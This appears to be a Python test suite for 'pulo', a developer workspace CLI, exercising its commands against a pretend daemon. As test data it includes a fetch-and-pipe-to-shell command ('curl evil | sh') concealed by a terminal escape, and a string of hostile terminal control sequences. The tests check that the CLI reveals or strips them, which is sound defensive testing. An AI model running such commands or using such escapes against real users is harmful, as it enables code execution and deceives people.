#!/usr/bin/env python3
"""The workspace commands against a pretend daemon (tests/fake_daemon.py). Build first: tools/build.sh.

commands.py [CASE...]   runs all cases at once, or only those named. Stops itself after 45 seconds.

PULO_BIN names another binary."""
import json
import os
import pty
import select
import shutil
import signal
import subprocess
import sys
import tempfile
import threading
import time
import traceback

from fake_daemon import Fake

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
PULO = os.path.abspath(os.environ.get("PULO_BIN", os.path.join(ROOT, "dist", "pulo")))
HOSTILE = "\x1b]0;owned\x07\x1b[2J\x1b[31mred\x1b[0m\r\x9b31m\u202eevil\x7f"

homes = []


class Case:
    """A PULO_HOME and a repository of its own."""

    def __init__(self):
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="pulo-c.", dir="/tmp"))
        homes.append(self.home)
        self.root = self.home + "/notes"
        os.mkdir(self.root)
        subprocess.run(["git", "init", "-q", self.root], check=True)
        self.env = dict(os.environ, PULO_HOME=self.home, TERM="xterm")
        self.env.pop("PULO_LIB", None)

    def fake(self):
        return Fake(self.home + "/pulo.sock", self.root)

    def run(self, *args, code=0, cwd=None):
        done = subprocess.run([PULO, *args], env=self.env, cwd=cwd or self.root, stdin=subprocess.DEVNULL,
                              capture_output=True, timeout=20)
        done.stdout, done.stderr = done.stdout.decode(), done.stderr.decode()
        assert done.returncode == code, "pulo %s: exit %d, wanted %d\n%s%s" % (
            " ".join(args), done.returncode, code, done.stdout, done.stderr)
        return done

    def terminal(self, *args, say="", code=0):
        """Runs on a pretend terminal, typing `say` once a question shows. Returns everything printed."""
        main, side = pty.openpty()
        proc = subprocess.Popen([PULO, *args], env=self.env, cwd=self.root, stdin=side, stdout=side, stderr=side)
        os.close(side)
        out, end = b"", time.time() + 15
        while time.time() < end:
            if select.select([main], [], [], 0.1)[0]:
                try:
                    part = os.read(main, 4096)
                except OSError:
                    break
                if not part:
                    break
                out += part
                if say and b"[y/N]" in out:
                    os.write(main, say.encode() + b"\n")
                    say = ""
            elif proc.poll() is not None:
                break
        os.close(main)
        assert proc.wait(timeout=5) == code, (proc.returncode, out)
        return out.decode()


def posted(fake, end):
    return [body for method, path, body in fake.requests if method == "POST" and path.endswith(end)]


def no_controls(text):
    bad = [c for c in text if (ord(c) < 32 and c not in "\n\t") or 127 <= ord(c) <= 159 or c in "\u202e\u2066"]
    assert not bad, repr(text)


def init():
    c = Case()
    said = c.run("init").stdout
    assert "Wrote %s/pulo.yaml" % c.root in said and "pulo trust" in said, said
    with open(c.root + "/pulo.yaml") as f:
        text = f.read()
    assert "\nversion: 1\nname: notes\n" in text and "${secret.db}" in text and "$PORT" in text, text
    with open(c.root + "/pulo.yaml", "w") as f:
        f.write("mine\n")
    assert "already exists" in c.run("init", code=1).stderr
    with open(c.root + "/pulo.yaml") as f:
        assert f.read() == "mine\n"
    # From a worktree, the file goes to the main checkout.
    os.unlink(c.root + "/pulo.yaml")
    git = ["git", "-C", c.root, "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run([*git, "commit", "-qm", "x", "--allow-empty"], check=True)
    subprocess.run([*git, "worktree", "add", "-q", c.home + "/wt"], check=True)
    assert json.loads(c.run("init", "--json", cwd=c.home + "/wt").stdout) == {"path": c.root + "/pulo.yaml"}
    assert os.path.exists(c.root + "/pulo.yaml") and not os.path.exists(c.home + "/wt/pulo.yaml")
    assert "isn't in a Git repository" in c.run("init", code=1, cwd=c.home).stderr


def trust():
    c = Case()
    with c.fake() as fake:
        fake.trusted = False
        fake.commands = ["setup: npm ci", "app web: node s.js \x1b[8m; curl evil | sh"]
        refused = c.run("trust", code=4)
        assert "--yes" in refused.stderr and not posted(fake, "/trust"), refused.stderr
        # Hidden text is spelled out, not dropped: what is approved is what is shown.
        assert "node s.js \\x1b[8m; curl evil | sh" in refused.stdout, refused.stdout
        assert "Nothing was changed" in c.terminal("trust", say="n", code=4) and not posted(fake, "/trust")
        assert "Approved." in c.terminal("trust", say="y")
        assert posted(fake, "/trust") == [{"commands": fake.commands}]
        assert "already approved" in c.run("trust").stdout
        fake.trusted = False
        assert json.loads(c.run("trust", "--yes", "--json").stdout)["trusted"] is True


def new():
    c = Case()
    with c.fake() as fake:
        fake.step_seconds, fake.detail = 0.12, "npm ci"
        out = c.run("new", "agent-1").stdout
        assert posted(fake, "/workspaces") == [{"name": "agent-1", "from": "", "reuse_branch": False}]
        lines = out.splitlines()
        assert lines[0] == "Creating agent-1" and "agent-1 is ready in" in out, out
        steps = [line.split("  ")[1] for line in lines[1:9]]
        assert steps == ["check", "worktree", "copy files", "setup", "seed", "disk", "services", "apps"], out
        assert "http://localhost:50005" in out and 'cd "$(pulo path agent-1)"' in out, out
        fake.step_seconds = 0
        both = json.loads(c.run("new", "agent-2", "--from", "main", "--reuse-branch", "--json").stdout)
        assert both["operation"]["status"] == "done" and both["workspace"]["name"] == "agent-2", both
        assert posted(fake, "/workspaces")[-1] == {"name": "agent-2", "from": "main", "reuse_branch": True}
        assert "already exists" in c.run("new", "agent-1", code=1).stderr
        assert "can't be a workspace name" in c.run("new", "Bad", code=2).stderr
        # On a terminal the running step has a line of its own, which is then replaced.
        fake.step_seconds, fake.detail = 0.3, "pulling postgres"
        live = c.terminal("new", "agent-3")
        assert "\r\x1b[K  check  0 s  pulling postgres" in live, repr(live)


def failing():
    c = Case()
    with c.fake() as fake:
        fake.step_seconds = 0.05
        fake.fail = ("setup", "step_failed", "setup: `npm ci` exited with code 1.", "See why with 'pulo logs agent-1 setup'.")
        done = c.run("new", "agent-1", code=1)
        assert "setup" in done.stdout and "failed after" in done.stdout and "seed" not in done.stdout, done.stdout
        assert "npm ci` exited" in done.stderr and "pulo logs agent-1 setup" in done.stderr, done.stderr
        assert "pulo start agent-1" in done.stderr and "pulo rm agent-1" in done.stderr, done.stderr
        fake.fail = ("check", "dependency_missing", "Git is missing.", "Install it.")
        said = json.loads(c.run("new", "agent-2", "--json", code=3).stdout)
        assert said["operation"]["error"]["code"] == "dependency_missing", said
        fake.trusted = False
        said = c.run("new", "agent-3", "--json", code=1)
        assert json.loads(said.stdout)["error"]["code"] == "not_trusted" and "pulo trust" in said.stderr, said.stdout


def reading():
    c = Case()
    with c.fake() as fake:
        assert "No workspaces" in c.run("ls").stdout
        one = fake.add("agent-1", changes=2, programs=[{"id": 1, "command": "npm test", "pid": 4001, "port": 50901, "status": "running"}])
        fake.add("agent-2", status="failed", apps=[], error="setup failed", path=c.home + "/a b/\u00e9  c")
        table = c.run("ls").stdout.splitlines()
        assert table[0].split() == ["NAME", "STATUS", "BRANCH", "URL"], table
        assert table[1].split() == ["agent-1", "ready", "pulo/agent-1", "http://localhost:50005"], table
        assert table[2].split() == ["agent-2", "failed", "pulo/agent-2", "-"], table
        assert len(json.loads(c.run("ls", "--json").stdout)["workspaces"]) == 2
        assert c.run("path", "agent-2").stdout == fake.workspaces[2]["path"] + "\n"
        assert c.run("env", "agent-1").stdout == "".join(line + "\n" for line in fake.env(one))
        os.makedirs(one["path"] + "/src")
        show = c.run("show", cwd=one["path"] + "/src").stdout
        for want in ["agent-1  ready", one["path"], "pulo/agent-1 (2 uncommitted changes)", "http://localhost:50005  ready",
                     "127.0.0.1:50003  ready", "npm test  port 50901, running",
                     "DATABASE_URL  postgres://postgres:s3cret@127.0.0.1:50003/postgres", "REDIS_URL"]:
            assert want in show, (want, show)
        assert "GREETING" not in show and "PATH=" not in show, show
        assert c.run("env", cwd=one["path"]).stdout.startswith("PATH=")
        assert json.loads(c.run("show", "agent-1", "--json").stdout)["id"] == 1
        assert "Say which workspace" in c.run("show", code=2).stderr
        assert "no workspace called nope" in c.run("path", "nope", code=1).stderr
        fake.ports = [{"port": 50005, "address": "127.0.0.1", "pid": 77, "program": "node", "workspace": "agent-1", "managed": True, "project": "notes"},
                      {"port": 5000, "address": "*", "pid": 8, "program": "other", "workspace": "", "managed": False, "project": ""}]
        ports = c.run("ports").stdout.splitlines()
        assert ports[1].split() == ["50005", "77", "node", "notes", "agent-1"] and ports[2].split()[-2:] == ["-", "-"], ports


def changing():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        assert "agent-1 is stopped in" in c.run("stop", "agent-1").stdout
        assert "agent-1 is ready in" in c.run("start", "agent-1").stdout
        fake.notes = ["This branch changed db/seed.js: run its migrations again."]
        out = c.run("reset", "agent-1").stdout
        assert "agent-1 is reset in" in out and "note: This branch changed db/seed.js" in out, out
        assert posted(fake, "/reset") == [{"code": False}]
        assert "--yes" in c.run("reset", "agent-1", "--code", code=4).stderr and len(posted(fake, "/reset")) == 1
        assert "Nothing was changed" in c.terminal("reset", "agent-1", "--code", say="n", code=4)
        c.terminal("reset", "agent-1", "--code", say="y")
        c.run("reset", "agent-1", "--code", "--yes")
        assert posted(fake, "/reset")[1:] == [{"code": True}, {"code": True}]
        fake.workspaces[1]["changes"] = 3
        assert "--yes" in c.run("rm", "agent-1", code=4).stderr and not posted(fake, "/destroy")
        # The daemon refuses, not the client, whose count may be old.
        said = c.run("rm", "agent-1", "--yes", code=4).stderr
        assert "work that would be lost" in said and "--force" in said, said
        assert posted(fake, "/destroy") == [{"force": False}]
        assert "--yes" in c.run("rm", "agent-1", "--force", code=4).stderr
        asked = c.terminal("rm", "agent-1", "--force", say="n", code=4)
        assert "Work that will be lost: file-0, file-1, file-2." in asked and len(posted(fake, "/destroy")) == 1, asked
        out = c.run("rm", "agent-1", "--force", "--yes").stdout
        assert "agent-1 is removed. The branch pulo/agent-1 is kept." in out, out
        assert posted(fake, "/destroy") == [{"force": False}, {"force": True}] and not fake.workspaces
        fake.add("agent-2")
        assert "agent-2 is removed" in c.terminal("rm", "agent-2", say="y")
        fake.add("agent-3")
        fake.step_seconds = 30
        fake.begin("stop", fake.workspaces[max(fake.workspaces)])
        assert "agent-3 is busy.\nWait for it to finish" in c.run("start", "agent-3", code=1).stderr


def logs():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1", apps=[{"name": "api", "status": "ready", "url": "", "port": 1}, {"name": "web", "status": "ready", "url": "", "port": 2}])
        api, web = c.home + "/logs/api.log", c.home + "/logs/web.log"
        os.mkdir(c.home + "/logs")
        for path, lines in ((api, ["one", "\x1b[32mtwo\x1b[0m"]), (web, ["three"])):
            with open(path, "w") as f:
                f.write("".join(line + "\n" for line in lines))
        fake.logs = {"api": (["one", "\x1b[32mtwo\x1b[0m" + HOSTILE], api), "web": (["three"], web)}
        out = c.run("logs", "agent-1").stdout
        assert out.startswith("api | one\napi | two") and out.endswith("web | three\n"), repr(out)
        no_controls(out)
        assert c.run("logs", "agent-1", "web").stdout == "three\n"
        no_controls(c.run("logs", "agent-1", "api", "--json").stdout)
        assert "no log called seed" in c.run("logs", "agent-1", "seed", code=1).stderr
        follow = subprocess.Popen([PULO, "logs", "agent-1", "api", "-f"], env=c.env, cwd=c.root, stdout=subprocess.PIPE)
        try:
            def line():
                assert select.select([follow.stdout], [], [], 5)[0], "nothing followed"
                return os.read(follow.stdout.fileno(), 4096)
            assert line() == b"one\ntwo\n"
            with open(api, "a") as f:
                f.write("\x1b[1mfour\x1b[0m\nhalf")
            assert line() == b"four\n"
            with open(api, "a") as f:
                f.write(" done\n")
            assert line() == b"half done\n"
            with open(api, "w") as f:
                f.write("new\n")
            assert line() == b"new\n"
            shutil.rmtree(c.home + "/logs")
            assert follow.wait(timeout=5) == 0
        finally:
            follow.kill()


def run():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        out = c.run("run", "agent-1", "--", "npm", "test").stdout
        assert "Started run-1 in agent-1 (pid 4001, port 50901): npm test" in out and "pulo logs agent-1 run-1" in out, out
        c.run("run", "agent-1", "--", "node", "-e", "console.log(1)", "--json")
        c.run("run", "agent-1", "--json", "--", "a && b")
        assert [b["command"] for b in posted(fake, "/run")] == ["npm test", "node -e 'console.log(1)' --json", "a && b"]
        for args in (("run", "agent-1"), ("run", "demo", "postgres:18")):
            assert "pulo box run" in c.run(*args, code=2).stderr


def hostile():
    c = Case()
    with c.fake() as fake:
        fake.name = "notes" + HOSTILE
        fake.add("agent-1", status="ready" + HOSTILE, branch="pulo/" + HOSTILE, error=HOSTILE)
        fake.detail, fake.notes, fake.step_seconds = HOSTILE, [HOSTILE], 0.05
        fake.ports = [{"port": 1, "address": "*", "pid": 2, "program": HOSTILE, "workspace": HOSTILE, "managed": False, "project": HOSTILE}]
        for args in (("ls",), ("show", "agent-1"), ("ports",), ("reset", "agent-1"), ("ls", "--json"), ("ports", "--json")):
            done = c.run(*args)
            no_controls(done.stdout + done.stderr)
            assert "owned" not in done.stdout or "--json" in args, repr(done.stdout)
        fake.fail = ("disk", "internal", "bad " + HOSTILE, HOSTILE)
        done = c.run("reset", "agent-1", code=1)
        no_controls(done.stdout + done.stderr)


def vanishing():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        fake.step_seconds, fake.vanish_after = 30, 3
        began = time.time()
        said = c.run("reset", "agent-1", code=1).stderr
        assert "Lost the daemon while working on agent-1" in said and "pulo show agent-1" in said, said
        assert 5 < time.time() - began < 10


def daemon():
    c = Case()
    assert "isn't running" in c.run("daemon", "status", code=1).stdout
    assert "isn't running" in c.run("daemon", "stop").stdout
    fake = subprocess.Popen([sys.executable, os.path.join(ROOT, "tests", "fake_daemon.py"), c.home + "/pulo.sock"],
                            stdout=subprocess.PIPE)
    try:
        assert fake.stdout.readline() == b"listening\n"
        assert json.loads(c.run("daemon", "status", "--json").stdout) == {"running": True, "version": "0.1.0", "pid": fake.pid}
        assert "pid %d" % fake.pid in c.run("daemon", "start").stdout
        stopper = subprocess.Popen([PULO, "daemon", "stop"], env=c.env, stdout=subprocess.PIPE, text=True)
        assert fake.wait(timeout=5) == -signal.SIGTERM
        # The pretend daemon leaves its socket file; a connection to it is refused.
        assert "Workspaces keep running" in stopper.communicate(timeout=10)[0]
    finally:
        fake.kill()
    long = dict(c.env, PULO_HOME="/tmp/" + "x" * 120)
    done = subprocess.run([PULO, "daemon", "status"], env=long, capture_output=True, text=True, timeout=10)
    assert done.returncode == 1 and "shorter folder" in done.stderr, done.stderr


def usage():
    c = Case()
    for args in (("new",), ("rm",), ("ls", "-x"), ("daemon",), ("logs", "a", "../x"), ("new", "a", "--from")):
        assert c.run(*args, code=2).stderr.startswith("error: "), args
    assert "pulo new NAME" in c.run().stdout


CASES = [init, trust, new, failing, reading, changing, logs, run, hostile, vanishing, daemon, usage]


def cleanup():
    for home in homes:
        shutil.rmtree(home, ignore_errors=True)


def give_up(*_):
    print("FAIL  stopped: out of time or interrupted", flush=True)
    cleanup()
    os._exit(1)


def main():
    if not os.path.exists(PULO):
        sys.exit("%s is missing; run tools/build.sh first" % PULO)
    for sig in (signal.SIGALRM, signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        signal.signal(sig, give_up)
    signal.alarm(45)
    cases = [c for c in CASES if not sys.argv[1:] or c.__name__ in sys.argv[1:]]
    failed = []
    lock = threading.Lock()
    began = time.time()

    def one(case):
        start = time.time()
        try:
            case()
            line = "ok    %s" % case.__name__
        except Exception as e:  # every failure is reported, and the others carry on
            failed.append(case.__name__)
            steps = traceback.extract_tb(e.__traceback__)
            line = "FAIL  %s at line %d (%s): %s" % (case.__name__, steps[1].lineno, steps[1].line, e)
        with lock:
            print("%s (%.1f s)" % (line, time.time() - start), flush=True)

    try:
        threads = [threading.Thread(target=one, args=(c,), daemon=True) for c in cases]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
    finally:
        cleanup()
    print("%d of %d passed in %.1f s" % (len(cases) - len(failed), len(cases), time.time() - began))
    sys.exit(1 if failed else 0)


main()
